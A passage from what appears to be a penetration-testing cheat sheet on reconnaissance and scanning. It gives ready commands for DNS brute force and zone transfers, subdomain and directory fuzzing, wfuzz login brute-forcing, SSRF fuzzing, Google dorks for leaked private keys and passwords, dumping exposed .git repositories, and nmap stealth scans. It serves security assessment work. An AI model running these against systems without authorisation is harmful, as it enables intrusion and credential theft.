**[`^        back to top        ^`](#overview)**

```shell
targetdomain.com
```

```shell
dnsmap targetdomain.com -w <Wordlst file.txt>
```

Brute Force, the file is saved in `/tmp`:

```shell
dnsmap targetdomain.com -r
```

---

#### DNSRecon

**[`^        back to top        ^`](#overview)**

DNSRecon DNS Brute Force:

```shell
dnsrecon -d TARGET -D /usr/share/wordlists/dnsmap.txt -t std --xml ouput.xml
```

Interrogate name servers:

```shell
dnsrecon -t std --json /root/Desktop/dnsrecon_std_results.json -d somedomain.com

dnsrecon -t axfr --json /root/Desktop/dnsrecon_axfr_results.json -d somedomain.com

dnsrecon --iw -f --threads 50 --lifetime 3 -t brt --json /root/Desktop/dnsrecon_brt_results.json -D subdomains-top1mil.txt -d somedomain.com
```

DNSRecon can perform a dictionary attack with a user-defined wordlist, but make sure to specify a full path to the wordlist; otherwise, DNSRecon might not recognize it.

Make sure to specify a full path to the output file; otherwise, it will default to `/usr/share/dnsrecon/` directory, i.e., to the root directory.

Extract subdomains from the results:

```shell
jq -r '.[] | select(.type | test("^A$|^CNAME$|^SRV$")) | .name // empty, .target // empty' dnsrecon_std_results.json | sort -uf | tee -a subdomains.txt
```

Extract IPs from the results:

```shell
jq -r '.[] | select(.type | test("^A$|^CNAME$|^PTR$")) | .address // empty' dnsrecon_std_results.json | sort -uf | tee -a ips.txt
```

Extract canonical names (CNAMEs) from the results:

```shell
jq -r '.[] | select(.type | test("^CNAME$")) | .target // empty' dnsrecon_std_results.json | sort -uf | tee -a cnames.txt
```

Reverse IP lookup:

```shell
dnsrecon --json /root/Desktop/dnsrecon_ptr_results.json -s -r 192.168.8.0/24
```

Extract subdomains from the reverse IP lookup results:

```shell
jq -r '.[] | if type == "array" then .[].name else empty end' dnsrecon_ptr_results.json | sort -uf | tee -a subdomains.txt
```

---

#### Fierce

**[`^        back to top        ^`](#overview)**

Interrogate name servers:

```shell
fierce -dns targetdomain.com

fierce -file fierce_std_results.txt --domain somedomain.com

fierce -file fierce_brt_results.txt --subdomain-file subdomains-top1mil.txt --domain somedomain.com
```

**By default, Fierce will perform dictionary attack with its built-in wordlist.**

---

#### host

**[`^        back to top        ^`](#overview)**

**Some DNS servers will not respond to DNS quieries of type 'ANY', use type 'A' instead.**

Gather IPs for the given subdomains (ask for `A` records):

```shell
for subdomain in $(cat subdomains.txt); do res=$(host -t A "${subdomain}" | grep -Po '(?<=has\ address\ )[^\s]+(?<!\.)'); if [[ ! -z $res ]]; then echo "${subdomain} | ${res//$'\n'/ | }"; fi; done | sort -uf | tee -a subdomains_to_ips.txt

grep -Po '(?<=\|\ )[^\s]+' subdomains_to_ips.txt | sort -uf | tee -a ips.txt
```

Check if subdomains are alive with [httpx](#httpx).

Check if IPs are alive with [Nmap](#nmap), performing a ping sweep.

Gather subdomains for the given IPs (ask for `PTR` records):

```shell
for ip in $(cat ips.txt); do res=$(host -t PTR "${ip}" | grep -Po '(?<=domain\ name\ pointer\ )[^\s]+(?<!\.)'); if [[ ! -z $res ]]; then echo "${ip} | ${res//$'\n'/ | }"; fi; done | sort -uf | tee -a ips_to_subdomains.txt

grep -Po '(?<=\|\ )[^\s]+' ips_to_subdomains.txt | sort -uf | tee -a subdomains.txt
```

Gather canonical names (CNAMEs) for the given dead subdomains (ask for `CNAME` records):

```shell
for subdomain in $(cat subdomains_errors.txt); do res=$(host -t CNAMES "${subdomain}" | grep -Po '(?<=is\ an\ alias\ for\ )[^\s]+(?<!\.)'); if [[ ! -z $res ]]; then echo "${subdomain} | ${res//$'\n'/ | }"; fi; done | sort -uf | tee -a subdomains_errors_to_cnames.txt

grep -Po '(?<=\|\ )[^\s]+' subdomains_errors_to_cnames.txt | sort -uf | tee -a subdomains_takeovers.txt
```

---

#### nslookup

**[`^        back to top        ^`](#overview)**

Resolve a given hostname to the corresponding IP.

```shell
nslookup targetorganization.com
```

Reverse DNS lookup:

```shell
nslookup -type=PTR IP_address
```

MX (Mail Exchange) lookup:

```shell
nslookup -type=MX domain
```

Zone Transfer using `nslookup` command:

```shell
nslookup
server domain.com
ls -d domain.com
```

Zone Transfer using `HOST` command:

```shell
host -t ns(Name Server) < domain >
host -t ns domain.com
```

After that test nameservers:

```shell
host -l < domain >  < nameserver >
host -l domain.com ns2.domain.com
```

---

#### Nmap Enumeration

**[`^        back to top        ^`](#overview)**

```shell
nmap -F --dns-server <dns server ip> <target ip range>
```

---

#### WHOIS

**[`^        back to top        ^`](#overview)**

Gather ASNs from IPs:

```shell
for ip in $(cat ips.txt); do res=$(whois -h whois.cymru.com "${ip}" | grep -Poi '^\d+'); if [[ ! -z $res ]]; then echo "${ip} | ${res//$'\n'/ | }"; fi; done | sort -uf | tee -a ips_to_asns.txt

grep -Po '(?<=\|\ )(?(?!\ \|).)+' ips_to_asns.txt | sort -uf | tee -a asns.txt
```

**If ASN belongs to a cloud provider, you will get a lot of CIDRs / IPs, which might not be all within your scope!**

Gather organization names from IPs:

```shell
for ip in $(cat ips.txt); do res=$(whois -h whois.arin.net "${ip}" | grep -Po '(?<=OrgName\:)[\s]+\K.+'); if [[ ! -z $res ]]; then echo "${ip} | ${res//$'\n'/ | }"; fi; done | sort -uf | tee -a ips_to_organization_names.txt

grep -Po '(?<=\|\ )(?(?!\ \|).)+' ips_to_organization_names.txt | sort -uf | tee -a organization_names.txt
```

Check if any of the IPs belong to [GitHub](https://github.com) organization, read more about GitHub takeover in this [H1 article](https://www.hackerone.com/application-security/guide-subdomain-takeovers).

---

### Amass

**[`^        back to top        ^`](#overview)**

Gather subdomains using OSINT:

```shell
amass enum -o amass_results.txt -trf resolvers.txt -d somedomain.com
```

**Amass has built-in DNS resolvers.**

Extract IPs from the results:

```shell
grep '(?<=(?:a_record|contains)\ \-\-\>\ )[^\s]+' amass_results.txt | sort -uf | tee -a ips.txt
```

Extract subdomains from the results:

```shell
grep '^[^\s]+(?=\ \(FQDN\))|(?<=ptr_record\ \-\-\>\ )[^\s]+' amass_results.txt | sort -uf | tee -a subdomains.txt
```

Extract canonical names (CNAMEs) from the results:

```shell
grep '(?<=(?:a_record|contains)\ \-\-\>\ )[^\s]+' amass_results.txt | sort -uf | tee -a cnames.txt
```

The below ASN and CIDR scans will take a long time to finish.

**If ASN belongs to a cloud provider, you will get a lot of CIDRs / IPs, which might not be all within your scope!**

Gather subdomains from ASN:

```shell
amass intel -o amass_asn_results.txt -trf resolvers.txt -asn 13337
```

Gather subdomains from CIDR:

```shell
amass intel -o amass_cidr_results.txt -trf resolvers.txt -cidr 192.168.8.0/24
```

---

### assetfinder

**[`^        back to top        ^`](#overview)**

Gather subdomains using OSINT:

```shell
assetfinder --subs-only somedomain.com | grep -v '*' | tee assetfinder_results.txt
```

---

### Sublist3r

**[`^        back to top        ^`](#overview)**

Gather subdomains using OSINT:

```shell
sublist3r -o sublister_results.txt -d somedomain.com
```

---

### Subfinder

**[`^        back to top        ^`](#overview)**

Installation:

```shell
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest
```

Gather subdomains using OSINT:

```shell
subfinder -t 10 -timeout 3 -nW -o subfinder_results.txt -rL resolvers.txt -d somedomain.com
```

**Subfinder has built-in DNS resolvers.**

Set your API keys in `/root/.config/subfinder/provider-config.yaml` file as following:

```shell
shodan:
  - SHODAN_API_KEY
censys:
  - CENSYS_API_ID:CENSYS_API_SECRET
github:
  - GITHUB_API_KEY
virustotal:
  - VIRUSTOTAL_API_KEY
```

---

### httpx

**[`^        back to top        ^`](#overview)**

Check if subdomains are alive, map live hosts:

```shell
httpx-toolkit -o httpx_results.txt -l subdomains.txt

httpx-toolkit -random-agent -json -o httpx_results.json -threads 100 -timeout 3 -l subdomains.txt -ports 80,81,443,4443,8000,8008,8080,8081,8403,8443,8888,9000,9008,9080,9081,9403,9443
```

Filter out subdomains from the JSON results:

```shell
jq -r 'select(."status_code" | tostring | test("^2|^3|^4")).url' httpx_results.json | sort -uf | tee -a subdomains_live_long.txt

jq -r 'select(."status_code" | tostring | test("^2")).url' httpx_results.json | sort -uf | tee -a subdomains_live_long_2xx.txt

jq -r 'select(."status_code" | tostring | test("^2|^4")).url' httpx_results.json | sort -uf | tee -a subdomains_live_long_2xx_4xx.txt

jq -r 'select(."status_code" | tostring | test("^3")).url' httpx_results.json | sort -uf | tee -a subdomains_live_long_3xx.txt

jq -r 'select(."status_code" | tostring | test("^401$")).url' httpx_results.json | sort -uf | tee -a subdomains_live_long_401.txt

jq -r 'select(."status_code" | tostring | test("^403$")).url' httpx_results.json | sort -uf | tee -a subdomains_live_long_403.txt

jq -r 'select(."status_code" | tostring | test("^4")).url' httpx_results.json | sort -uf | tee -a subdomains_live_long_4xx.txt

jq -r 'select(."status_code" | tostring | test("^5")).url' httpx_results.json | sort -uf | tee -a subdomains_live_long_5xx.txt

grep -Po 'http\:\/\/[^\s]+' subdomains_live_long.txt | sort -uf | tee -a subdomains_live_long_http.txt

grep -Po 'https\:\/\/[^\s]+' subdomains_live_long.txt | sort -uf | tee -a subdomains_live_long_https.txt

grep -Po '(?<=\:\/\/)[^\s]+' subdomains_live_long.txt | sort -uf | tee -a subdomains_live_short.txt

grep -Po '(?<=http\:\/\/)[^\s]+' subdomains_live_long.txt | sort -uf | tee -a subdomains_live_short_http.txt

grep -Po '(?<=https\:\/\/)[^\s]+' subdomains_live_long.txt | sort -uf | tee -a subdomains_live_short_https.txt

grep -Po '(?<=\:\/\/)[^\s\:]+' subdomains_live_long.txt | sort -uf | tee -a subdomains_live.txt
```

Check if a path exists on a web server:

```shell
httpx-toolkit -status-code -content-length -o httpx_results.txt -l subdomains_live_long.txt -path /.git
```

---

### gau

**[`^        back to top        ^`](#overview)**

Gather URLs from the [wayback machine](https://archive.org):

```shell
getallurls somedomain.com | tee gau_results.txt

for subdomain in $(cat subdomains_live.txt); do getallurls "${subdomain}"; done | sort -uf | tee gau_results.txt
```

Filter out URLs from the results:

```shell
httpx-toolkit -random-agent -json -o httpx_gau_results.json -threads 100 -timeout 3 -r resolvers.txt -l gau_results.txt

jq -r 'select(."status_code" | tostring | test("^2")).url' httpx_gau_results.json | sort -uf | tee -a gau_2xx_results.txt

jq -r 'select(."status_code" | tostring | test("^2|^4")).url' httpx_gau_results.json | sort -uf | tee -a gau_2xx_4xx_results.txt

jq -r 'select(."status_code" | tostring | test("^3")).url' httpx_gau_results.json | sort -uf | tee -a gau_3xx_results.txt

jq -r 'select(."status_code" | tostring | test("^401$")).url' httpx_gau_results.json | sort -uf | tee -a gau_401_results.txt

jq -r 'select(."status_code" | tostring | test("^403$")).url' httpx_gau_results.json | sort -uf | tee -a gau_403_results.txt
```

---

### urlhunter

**[`^        back to top        ^`](#overview)**

Installation:

```shell
go install -v github.com/utkusen/urlhunter@latest
```

Gather URLs from URL shortening services:

```shell
urlhunter -o urlhunter_results.txt -date latest -keywords subdomains_live.txt
```

---

### wfuzz

**[`^        back to top        ^`](#overview)**

Wfuzz has been created to facilitate the task in web applications assessments and it is based on a simple concept: it replaces any reference to the `FUZZ` keyword by the value of a given payload.

```shell
pipx install wfuzz
```

Let's search the subdomains with wfuzz:

```shell
wfuzz -c -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u "<host>" -H "Host: FUZZ.<host>" --hl 7

wfuzz -c -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt --hc 400,404,403 -H "Host: FUZZ.<host>" -u http://<host> -t 100

wfuzz -H "Host: FUZZ.<host>" --hw 11 -c -z file,"/usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt" http://<host>/
```

Fuzz directories:

```shell
wfuzz -t 30 -f wfuzz_results.txt --hc 404,405 -X GET -u https://somesite.com/WFUZZ -w directory-list-lowercase-2.3-medium.txt
```

Let's search the directories and files with wfuzz:

```shell
wfuzz -c -z file,/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-small.txt --sc 200,202,204,301,302,307,403 http://<host>/FUZZ
```

Login Form bruteforce. POST, Single list, filter string (hide):

```shell
wfuzz -c -w users.txt --hs "Login name" -d "name=FUZZ&password=FUZZ&autologin=1&enter=Sign+in" http://<host>/zabbix/index.php
#Here we have filtered by line
```

Login Form bruteforce. POST, 2 lists, filter code (show):

```shell
wfuzz.py -c -z file,users.txt -z file,pass.txt --sc 200 -d "name=FUZZ&password=FUZ2Z&autologin=1&enter=Sign+in" http://<host>/zabbix/index.php
#Here we have filtered by code
```

Login Form bruteforce. GET, 2 lists, filter string (show), proxy, cookies:

```shell
wfuzz -c -w users.txt -w pass.txt --ss "Welcome " -p 127.0.0.1:8080:HTTP -b "PHPSESSIONID=1234567890abcdef;customcookie=hey" "http://example.com/index.php?username=FUZZ&password=FUZ2Z&action=sign+in"
```

Cookie/Header bruteforce (vhost brute). Cookie, filter code (show), proxy:

```shell
wfuzz -c -w users.txt -p 127.0.0.1:8080:HTTP --ss "Welcome " -H "Cookie:id=1312321&user=FUZZ"  "http://example.com/index.php"
```

Cookie/Header bruteforce (vhost brute). User-Agent, filter code (hide), proxy:

```shell
wfuzz -c -w user-agents.txt -p 127.0.0.1:8080:HTTP --ss "Welcome " -H "User-Agent: FUZZ"  "http://example.com/index.php"
```

Fuzz parameter values:

```shell
wfuzz -t 30 -f wfuzz_results.txt --hc 404,405 -X GET -u "https://somesite.com/someapi?someparam=WFUZZ" -w somewordlist.txt

wfuzz -t 30 -f wfuzz_results.txt --hc 404,405 -X POST -H "Content-Type: application/x-www-form-urlencoded" -u "https://somesite.com/someapi" -d "someparam=WFUZZ" -w somewordlist.txt

wfuzz -t 30 -f wfuzz_results.txt --hc 404,405 -X POST -H "Content-Type: application/json" -u "https://somesite.com/someapi" -d "{\"someparam\": \"WFUZZ\"}" -w somewordlist.txt
```

Fuzz parameters:

```shell
wfuzz -t 30 -f wfuzz_results.txt --hc 404,405 -X GET -u "https://somesite.com/someapi?WFUZZ=somevalue" -w somewordlist.txt

wfuzz -t 30 -f wfuzz_results.txt --hc 404,405 -X POST -H "Content-Type: application/x-www-form-urlencoded" -u "https://somesite.com/someapi" -d "WFUZZ=somevalue" -w somewordlist.txt

wfuzz -t 30 -f wfuzz_results.txt --hc 404,405 -X POST -H "Content-Type: application/json" -u "https://somesite.com/someapi" -d "{\"WFUZZ\": \"somevalue\"}" -w somewordlist.txt
```

Additional example, internal SSRF fuzzing:

```shell
wfuzz -t 30 -f wfuzz_results.txt --hc 404,405 -X GET -u "https://somesite.com/someapi?url=127.0.0.1:WFUZZ" -w ports.txt

wfuzz -t 30 -f wfuzz_results.txt --hc 404,405 -X GET -u "https://somesite.com/someapi?url=WFUZZ:80" -w ips.txt
```

| Option | Description |
| --- | --- |
| -f | Store results in the output file |
| -t | Specify the number of concurrent connections (10 default) |
| -s | Specify time delay between requests (0 default) |
| -u | Specify a URL for the request |
| -w | Specify a wordlist file |
| -X | Specify an HTTP method for the request, i.e., HEAD or FUZZ |
| -b | Specify a cookie for the requests |
| -d | Use post data |
| -H | Use header |
| --hc/--hl/--hw/--hh | Hide responses with the specified code/lines/words/chars |
| --sc/--sl/--sw/--sh| Show responses with the specified code/lines/words/chars |
| --ss/--hs| Show/hide responses with the specified regex within the content |

---

### Directory Fuzzing

**[`^        back to top        ^`](#overview)**

**Don't forget that GNU/Linux OS has a case sensitive file system, so make sure to use the right wordlists.**

If you don't get any hits while brute forcing directories, try to brute force files by specifying file extensions.

The below tools support recursive directory and file search. Also, they might take a long time to finish depending on the used settings and wordlist.

---

#### dirb

**[`^        back to top        ^`](#overview)**

```shell
dirb http://target.com /path/to/wordlist
```

```shell
dirb http://target.com /path/to/wordlist -X .sh,.txt,.htm,.php,.cgi,.html,.pl,.bak,.old
```

---

#### DirBuster

**[`^        back to top        ^`](#overview)**

All DirBuster's wordlists are located at `/usr/share/dirbuster/wordlists/` directory.

---

#### Dirsearch

**[`^        back to top        ^`](#overview)**

Let's search the directories with dirsearch.

```shell
dirsearch -u http://<host>:port/ --exclude-status 403,404,400,401 -o dir
```

Let's search with file extension:

```shell
dirsearch -u target.com -e sh,txt,htm,php,cgi,html,pl,bak,old
```

```shell
dirsearch -u target.com -e sh,txt,htm,php,cgi,html,pl,bak,old -w path/to/wordlist
```

```shell
dirsearch -u https://target.com -e .
```

---

#### feroxbuster

**[`^        back to top        ^`](#overview)**

Brute force directories on a web server:

```shell
cat subdomains_live_long.txt | feroxbuster --stdin -k -n --auto-bail --random-agent -t 50 -T 3 --json -o feroxbuster_results.txt -s 200,301,302,401,403 -w raft-small-directories-lowercase.txt
```

This tool is way faster than [DirBuster](#dirbuster).

Filter out directories from the results:

```shell
jq -r 'select(.status | tostring | test("^2")).url' feroxbuster_results.json | sort -uf | tee -a directories_2xx.txt

jq -r 'select(.status | tostring | test("^2|^4")).url' feroxbuster_results.json | sort -uf | tee -a directories_2xx_4xx.txt

jq -r 'select(.status | tostring | test("^3")).url' feroxbuster_results.json | sort -uf | tee -a directories_3xx.txt

jq -r 'select(.status | tostring | test("^401$")).url' feroxbuster_results.json | sort -uf | tee -a directories_401.txt

jq -r 'select(.status | tostring | test("^403$")).url' feroxbuster_results.json | sort -uf | tee -a directories_403.txt
```

| Option | Description |
| --- | --- |
| -u | The target URL (required, unless --stdin \| --resume-from is used) |
| --stdin | Read URL(s) from STDIN |
| -a/-A | Sets the User-Agent (default: feroxbuster\/x.x.x) \/ Use a random User-Agent |
| -x | File extension(s) to search for (ex: -x php -x pdf,js) |
| -m | Which HTTP request method(s) should be sent (default: GET) |
| --data | Request's body; can read data from a file if input starts with an \@(ex: \@post.bin) |
| -H | Specify HTTP headers to be used in each request (ex: -H header:val -H 'stuff:things') |
| -b | Specify HTTP cookies to be used in each request (ex: -b stuff=things) |
| -Q | Request's URL query parameters (ex: -Q token=stuff -Q secret=key) |
| -f | Append \/ to each request's URL |
| -s | Status Codes to include (allow list) (default: 200,204,301,302,307,308,401,403,405) |
| -T | Number of seconds before a client's request times out (default: 7) |
| -k | Disables TLS certificate validation for the client |
| -t | Number of concurrent threads (default: 50) |
| -n | Do not scan recursively |
| -w | Path to the wordlist |
| --auto-bail | Automatically stop scanning when an excessive amount of errors are encountered |
| -B | Automatically request likely backup extensions for "found" URLs (default: ~, .bak, .bak2, .old, .1) |
| -q | Hide progress bars and banner (good for tmux windows w/ notifications) |
| -o | Output file to write results to (use w/ --json for JSON entries) |

---

#### ffuf

**[`^        back to top        ^`](#overview)**

Directory fuzzing:

```shell
ffuf -u http://<host>/FUZZ -w /usr/share/dirb/wordlists/common.txt -mc 200,204,301,302,307

ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt -u "http://<host>/FUZZ" -c
```

Subdomain search with ffuf:

```shell
ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u "<host>" -H "HOST: FUZZ.<host>" -c -fs 169
```

#### gobuster

**[`^        back to top        ^`](#overview)**

```shell
gobuster -u https://target.com -w /usr/share/wordlists/dirb/big.txt
```

Let's search the directories with gobuster. In the parameters we specify the number of threads 128 (`-t`), URL (`-u`), dictionary (`-w`) and extensions we are interested in (`-x`).

```shell
gobuster dir -t 128 -k -u <host> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html,sh,cgi
gobuster dir -t 50 -k -u http://<host>:49663 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -s '200,301' --no-error
```

Let's search the subdomains with gobuster:

```shell
gobuster vhost -u <host> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -k

gobuster vhost -u <host> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain -t 20
```

If we see DNS server in the ports, so let's try to crawl domains:

```shell
gobuster dns -d <host> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -r <host>:53
```

---

### Google Dorks

**[`^        back to top        ^`](#overview)**

Google Dork databases:

* [exploit-db.com/google-hacking-database](https://www.exploit-db.com/google-hacking-database)
* [cxsecurity.com/dorks](https://cxsecurity.com/dorks)
* [pentest-tools.com/information-gathering/google-hacking](https://pentest-tools.com/information-gathering/google-hacking)
* [opsdisk/pagodo/blob/master/dorks/all_google_dorks.txt](https://github.com/opsdisk/pagodo/blob/master/dorks/all_google_dorks.txt)

Check the list of `/.well-known/` files [here](https://www.iana.org/assignments/well-known-uris/well-known-uris.xhtml).

Google Dorking will not show directories nor files that are disallowed in `robots.txt`, to check for such directories and files use [httpx](#httpx).

Append `site:www.somedomain.com` to limit your scope to a specified subdomain.

Append `site:*.somedomain.com` to limit your scope to all subdomains.

Append `site:*.somedomain.com -www` to exclude `www` subdomain from the results.

Simple Google Dorks:

```shell
inurl:/robots.txt intext:disallow ext:txt

inurl:/.well-known/security.txt ext:txt

inurl:/info.php intext:"php version" ext:php

intitle:"index of /" intext:"parent directory"

intitle:"index of /.git" intext:"parent directory"

inurl:/gitweb.cgi

intitle:"Dashboard [Jenkins]"

(intext:"mysql database" AND intext:db_password) ext:txt

intext:-----BEGIN PGP PRIVATE KEY BLOCK----- (ext:pem OR ext:key OR ext:txt)
```

---

### Chad

**[`^        back to top        ^`](#overview)**

Find and download files using a Google Dork:

```shell
mkdir chad_downloads

chad -nsos -o chad_downloads_results.json -dir chad_downloads -tr 200 -q "ext:txt OR ext:json OR ext:yml OR ext:pdf OR ext:doc OR ext:docx OR ext:xls OR ext:xlsx OR ext:zip OR ext:tar OR ext:rar OR ext:gzip OR ext:7z" -s *.somedomain.com
```

Extract authors (and more) from the files:

```shell
apt -y install libimage-exiftool-perl

exiftool -S chad_downloads | grep -Po '(?<=Author\:\ ).+' | sort -uf | tee -a people.txt
```

Find directory listings using a Google Dork:

```shell
chad -nsos chad_directory_listings_results.json -tr 200 -q 'intitle:"index of /" intext:"parent directory"' -s *.somedomain.com
```

More about project at [ivan-sincek/chad](https://github.com/ivan-sincek/chad).

---

### PhoneInfoga

**[`^        back to top        ^`](#overview)**

Download the latest version from [GitHub](https://github.com/sundowndev/phoneinfoga/releases) and check how to [install](#0-install-and-setup-tools) the tool.

Get a phone number information:

```shell
phoneinfoga scan -n +1111111111
```

Get a phone number information using the web UI:

```shell
phoneinfoga serve
```

Navigate to `http://localhost:5000` with your preferred web browser.

---

### git-dumper

**[`^        back to top        ^`](#overview)**

Try to reconstruct a GitHub repository, i.e., get the source code, based on the commit history from a public `/.git` directory:

```shell
# git-dumper <URL> <output directory>
git-dumper https://somesite.com/.git git_dumper_results
```

This tool might not be able to reconstruct the whole repository every time, but it could still reveal some sensitive information.

Some additional `git` commands to try on the cloned `/.git` directory:

```shell
git status

git log

git checkout -- .

git restore .
```

Use [Google Dorking](#google-dorks) and [Chad](#chad) to find more targets.

---

### TruffleHog

**[`^        back to top        ^`](#overview)**

Installation:

```shell
git clone https://github.com/trufflesecurity/trufflehog && cd trufflehog

go install
```

Search for sensitive information inside a single repository or the whole organization on GitHub:

```shell
trufflehog git https://github.com/trufflesecurity/test_keys --only-verified --json

trufflehog github --org=trufflesecurity --only-verified --json
```

Search for sensitive information inside files and directories:

```shell
trufflehog filesystem somefile_1.txt somefile_2.txt somedir1 somedir2
```
---

### katana

**[`^        back to top        ^`](#overview)**

Installation:

```shell
go install -v github.com/projectdiscovery/katana/cmd/katana@latest
```

Crawl a website:

```shell
katana -timeout 3 -retry 1 -c 30 -o katana_results.txt -ps -jc -iqp -d 1 -u https://somesite.com/home

katana -timeout 3 -retry 1 -c 30 -o katana_results.txt -ps -jc -iqp -d 1 -u subdomains_live_long_2xx.txt
```

---

### Scrapy Scraper

**[`^        back to top        ^`](#overview)**

Crawl a website, download, and beautify minified JavaScript files:

```shell
scrapy-scraper -cr 30 -a random -o scrapy_scraper_results.txt -p -r 1 -dir somedir -u https://somesite.com/home

scrapy-scraper -cr 30 -a random -o scrapy_scraper_results.txt -p -r 1 -dir somedir -u subdomains_live_long_2xx.txt
```

In case you get no results while using Playwright's headless browser, try updating it:

```shell
pip3 install --upgrade playwright

playwright install chromium
```

Scrape the JavaScript files for sensitive information using [TruffleHog](#trufflehog).

---

### snallygaster

**[`^        back to top        ^`](#overview)**

Download the latest version from [GitHub](https://github.com/hannob/snallygaster/releases). See how to [install](#0-install-and-setup-tools) the tool.

Search a web server for sensitive files:

```shell
snallygaster --nowww somesite.com | tee snallygaster_results.txt

for subdomain in $(cat subdomains_live_short_http.txt); do snallygaster --nohttps --nowww "${subdomain}"; done | tee snallygaster_http_results.txt

for subdomain in $(cat subdomains_live_short_https.txt); do snallygaster --nohttp --nowww "${subdomain}"; done | tee snallygaster_https_results.txt
```

---

### IIS Tilde Short name Scanning

**[`^        back to top        ^`](#overview)**

Download:

```shell
git clone https://github.com/irsdl/IIS-ShortName-Scanner && cd IIS-ShortName-Scanner/release
```

Search an IIS server for files and directories:

```shell
java -jar iis_shortname_scanner.jar 2 30 https://somesite.com
```

---

### WhatWeb

**[`^        back to top        ^`](#overview)**

Identify a website:

```shell
whatweb -v somesite.com
```

---

### Parsero

**[`^        back to top        ^`](#overview)**

Test all `robots.txt` entries:

```shell
parsero -sb -u somesite.com
```

---

### EyeWitness

**[`^        back to top        ^`](#overview)**

Grab screenshots from websites:

```shell
eyewitness --no-prompt --no-dns --threads 5 --timeout 3 -d eyewitness_results -f subdomains_live_long.txt
```

To check the screenshots, navigate to `eyewitness_results/screens` directory.

---

### Wordlists

**[`^        back to top        ^`](#overview)**

You can find `rockyou.txt` inside `/usr/share/wordlists/` directory or inside [SecLists](https://github.com/danielmiessler/SecLists) – a useful collection of multiple types of wordlists for security assessments.

Install SecLists (the collection will be stored at `/usr/share/seclists/` directory):

```shell
apt update && apt install seclists
```

Another popular wordlist collections:

* [ayoubfathi/leaky-paths](https://github.com/ayoubfathi/leaky-paths)
* [xmendez/wfuzz](https://github.com/xmendez/wfuzz)
* [assetnote/commonspeak2-wordlists](https://github.com/assetnote/commonspeak2-wordlists)
* [weakpass.com/wordlist](https://weakpass.com/wordlist)
* [packetstormsecurity.com/Crackers/wordlists](https://packetstormsecurity.com/Crackers/wordlists)

---

## 2. Scanning/Enumeration

**[`^        back to top        ^`](#overview)**

> [!TIP]
> 1. Keep in mind that web applications or services can be hosted on other ports besides 80 (HTTP) and 443 (HTTPS), e.g., they can be hosted on port 8443 (HTTPS).
>
> 2. Keep in mind that on ports 80 (HTTP) and 443 (HTTPS) a web server can host different web applications or services. Use [Ncat](#ncat) or Telnet for banner grabbing.
>
> 3. Keep in mind that on different URL paths a web server can host different web applications or services, e.g., `somesite.com/app_one/` and `somesite.com/app_two/`.
>
> 4. While scanning for vulnerabilities or running other intensive scans, periodically check the web application or service if it crashed, so that you can alert your client as soon as possible; or in case you got rate limited by the web application firewall (WAF) or some other security product, so that you can pause your scans because all your subsequent requests will be blocked and your results will be incomplete.
>
> 5. If a web application or service all of sudden stops responding, try to access the web application or service using your mobile data (4G/5G), i.e., using a different IP. It is possible that your current IP was temporarily blocked.
>
> 6. Send an email message to a non-existent address at target's domain, it will often reveal useful internal network information through a nondelivery notification (NDN).
>
> 7. Get a free [Nessus Community](https://community.tenable.com/s/article/Nessus-Essentials), and if you can afford it, get [Burp Suite Professional](https://portswigger.net/burp) or [Caido](https://caido.io).

---

### 2.1 Useful Websites

**[`^        back to top        ^`](#overview)**

* [ipaddressguide.com/cidr](https://www.ipaddressguide.com/cidr) – CIDR to IP range conversion.
* [account.arin.net/public/cidrCalculator](https://account.arin.net/public/cidrCalculator) – ARIN CIDR calculator.
* [calculator.net/ip-subnet-calculator.html](https://www.calculator.net/ip-subnet-calculator.html) – subnet mask calculator.
* [subnet-calculator.com/cidr.php](http://www.subnet-calculator.com/cidr.php) – IP subnet and CIDR calculator.
* [speedguide.net/ports.php](https://www.speedguide.net/ports.php) – TCP/UDP port database.
* [securityheaders.com](https://securityheaders.com) – HTTP security headers check.
* [csp-evaluator.withgoogle.com](https://csp-evaluator.withgoogle.com) – Content Security Policy evaluator.
* [mxtoolbox.com/blacklists.aspx](https://mxtoolbox.com/blacklists.aspx) – check IP/domain against blacklists.
 
---

### masscan

**[`^        back to top        ^`](#overview)**

Scan all TCP and UDP ports from interface `tun0` at 1000 packets per second.

```shell
masscan -e tun0 -p1-65535,U:1-65535 <host> --rate=1000
```

---

### rustscan

**[`^        back to top        ^`](#overview)**

Fast scan all ports:

```shell
rustscan --ulimit=5000 --range=1-65535 -a <host> -- -A -sC
```

---

### Nmap

**[`^        back to top        ^`](#overview)**

> [!TIP]
> For better results, use IPs instead of domain names.

Ping sweep, map live hosts:

```shell
nmap -sn -n 192.168.8.0/24 | grep for | cut -d" " -f5

nmap -sn -oG nmap_ping_sweep_results.txt 192.168.8.0/24

nmap -sn -oG nmap_ping_sweep_results.txt -iL cidrs.txt
```

> [!TIP]
> Some web servers will not respond to ping (ICMP) requests, so the mapping of the live hosts will not be accurate.

Extract live hosts from the results:

```shell
grep -Po '(?<=Host\:\ )[^\s]+' nmap_ping_sweep_results.txt | sort -uf | tee -a ips_live.txt
```

Quick scan:

```shell
nmap -T4 -F 192.168.8.0/24
nmap -sV -T4 -O -F --version-light 192.168.8.0/24
```

TCP scan, all ports:

```shell
nmap -nv -sS -sV -sC -Pn -oN nmap_tcp_results.txt -p- 192.168.8.0/24

nmap -nv -sS -sV -sC -Pn -oN nmap_tcp_results.txt -p- -iL cidrs.txt
```

Automate TCP scan:

```shell
mkdir nmap_tcp_results

for ip in $(cat ips_live.txt); do nmap -nv -sS -sV -sC -Pn -oN "nmap_tcp_results/nmap_tcp_results_${ip//./_}.txt" -p- "${ip}"; done
```

Stealth scan:

```shell
nmap -sS $ip
```

Only open ports and banner grab:

```shell
nmap -n -Pn -sS $ip --open -sV
```

Stealth scan using FIN scan:

```shell
nmap -sF $ip
```

UDP scan, only important ports:

```shell
